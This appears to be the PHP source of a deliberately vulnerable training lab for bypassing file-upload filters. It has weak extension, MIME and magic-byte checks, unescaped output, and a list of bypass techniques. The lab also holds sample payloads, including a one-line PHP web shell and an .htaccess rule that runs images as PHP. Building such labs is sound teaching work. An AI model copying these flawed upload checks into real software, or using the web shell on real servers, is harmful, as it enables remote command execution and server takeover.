<?php
// DVPS - Advanced Upload Bypass Lab
$vuln = $_GET['vuln'] ?? 'extension';
$message = '';

// Create secure upload directory
$upload_dir = 'protected_uploads/';
if (!is_dir($upload_dir)) {
    mkdir($upload_dir, 0755, true);
}

if ($_FILES['file']) {
    $filename = $_FILES['file']['name'];
    $temp_file = $_FILES['file']['tmp_name'];
    $file_size = $_FILES['file']['size'];
    $file_type = $_FILES['file']['type'];

    switch($vuln) {
        case 'extension':
            // Advanced extension filtering
            $blocked_extensions = ['php', 'phtml', 'php3', 'php4', 'php5', 'php7', 'phar'];
            $extension = strtolower(pathinfo($filename, PATHINFO_EXTENSION));

            // Check for double extensions
            if (preg_match('/\.php\./', $filename) || in_array($extension, $blocked_extensions)) {
                $message = "❌ Blocked: PHP files not allowed!";
            } else {
                // Also check MIME type
                $allowed_mime = ['image/jpeg', 'image/png', 'image/gif', 'text/plain'];
                if (!in_array($file_type, $allowed_mime)) {
                    $message = "❌ Blocked: Invalid file type!";
                } else {
                    move_uploaded_file($temp_file, $upload_dir . $filename);
                    $message = "✅ File uploaded successfully!";
                }
            }
            break;

        case 'mime':
            // MIME type and content verification
            $allowed_mime = ['image/jpeg', 'image/png', 'image/gif'];
            $finfo = finfo_open(FILEINFO_MIME_TYPE);
            $detected_type = finfo_file($finfo, $temp_file);
            finfo_close($finfo);

            if (!in_array($detected_type, $allowed_mime)) {
                $message = "❌ Blocked: MIME type verification failed!";
            } else {
                // Check file content for PHP tags
                $content = file_get_contents($temp_file);
                if (preg_match('/<\?php|<\?=|script|eval\(/i', $content)) {
                    $message = "❌ Blocked: Malicious content detected!";
                } else {
                    move_uploaded_file($temp_file, $upload_dir . $filename);
                    $message = "✅ File uploaded successfully!";
                }
            }
            break;

        case 'complex':
            // Multiple security layers
            $blocked_extensions = ['php', 'phtml', 'htaccess'];
            $extension = strtolower(pathinfo($filename, PATHINFO_EXTENSION));

            // Check extension
            if (in_array($extension, $blocked_extensions)) {
                $message = "❌ Layer 1: Extension blocked!";
                break;
            }

            // Check MIME type
            $allowed_mime = ['image/jpeg', 'image/png', 'image/gif'];
            if (!in_array($file_type, $allowed_mime)) {
                $message = "❌ Layer 2: MIME type blocked!";
                break;
            }

            // Check file signature (magic bytes)
            $magic_bytes = bin2hex(file_get_contents($temp_file, false, null, 0, 4));
            $valid_signatures = [
                'ffd8ffe0', // JPEG
                '89504e47', // PNG
                '47494638'  // GIF
            ];

            if (!in_array($magic_bytes, $valid_signatures)) {
                $message = "❌ Layer 3: Invalid file signature!";
                break;
            }

            // Size limit
            if ($file_size > 100000) {
                $message = "❌ Layer 4: File too large!";
                break;
            }

            move_uploaded_file($temp_file, $upload_dir . $filename);
            $message = "✅ All security layers bypassed! File uploaded.";
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Upload Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ Upload Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> Protection</h3>
            <p>Try these advanced bypass techniques:</p>

            <div class="bypass-list">
                <h4>Bypass Techniques:</h4>
                <ul>
                    <li><strong>Double Extension:</strong> shell.php.jpg</li>
                    <li><strong>Case Manipulation:</strong> shell.PHp, shell.PhP</li>
                    <li><strong>Null Byte:</strong> shell.php%00.jpg</li>
                    <li><strong>Extra Dot:</strong> shell.php.</li>
                    <li><strong>Space Padding:</strong> shell.php .jpg</li>
                    <li><strong>Polyglot Files:</strong> Valid image that's also PHP</li>
                    <li><strong>.htaccess Override:</strong> Modify server parsing</li>
                    <li><strong>MIME Spoofing:</strong> Fake Content-Type headers</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=extension">Extension Filter</a> |
            <a href="?vuln=mime">MIME + Content Check</a> |
            <a href="?vuln=complex">Multi-Layer Security</a>
        </div>

        <form method="POST" enctype="multipart/form-data">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            Select file: <input type="file" name="file">
            <button type="submit">Upload</button>
        </form>

        <?php if ($message): ?>
            <div class="<?= strpos($message, '❌') !== false ? 'error' : 'message' ?>">
                <?= $message ?>
            </div>
        <?php endif; ?>

        <?php if (is_dir($upload_dir) && $files = scandir($upload_dir)): ?>
            <div class="vuln-type">
                <h4>Uploaded Files:</h4>
                <ul>
                    <?php foreach ($files as $file): ?>
                        <?php if ($file !== '.' && $file !== '..'): ?>
                            <li>
                                <a href="<?= $upload_dir . $file ?>" target="_blank"><?= $file ?></a>
                                <?php if (stripos($file, '.php') !== false): ?>
                                    <span style="color: red;">(PHP File Uploaded!)</span>
                                <?php endif; ?>
                            </li>
                        <?php endif; ?>
                    <?php endforeach; ?>
                </ul>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Sample Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 150px; font-family: monospace;">
# Create polyglot JPEG/PHP file
echo '&lt;?php system($_GET["cmd"]); ?>' >> shell.jpg

# .htaccess attack
AddType application/x-httpd-php .jpg

# Double extension
shell.php.jpg

# Case manipulation
shell.PHp

# Null byte (if system allows)
shell.php%00.jpg

# Extra characters
shell.php .
            </textarea>
        </div>
    </div>
</body>
</html>
